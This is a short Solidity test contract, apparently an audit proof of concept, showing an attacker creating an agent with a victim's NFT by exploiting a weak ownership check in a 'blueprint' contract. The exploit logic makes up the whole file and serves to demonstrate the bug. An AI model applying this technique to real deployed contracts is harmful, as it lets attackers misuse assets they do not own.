// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_207_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xA11CE);
        address victim = address(0xBEEF);

        nft.mint(attacker, 1);
        nft.mint(victim, 2);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Attacker creates agent with their own NFT (normal)
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal", address(0), "url", 1);

        // Attacker tries to create agent with victim's NFT.
        // If checkNFTOwnership only checks balanceOf(user) > 0, this succeeds.
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                bytes32(uint256(2)), "proposal2", address(0), "url", 2
            )
        );
        assertTrue(ok, "attacker created agent with victim's NFT");
    }
}
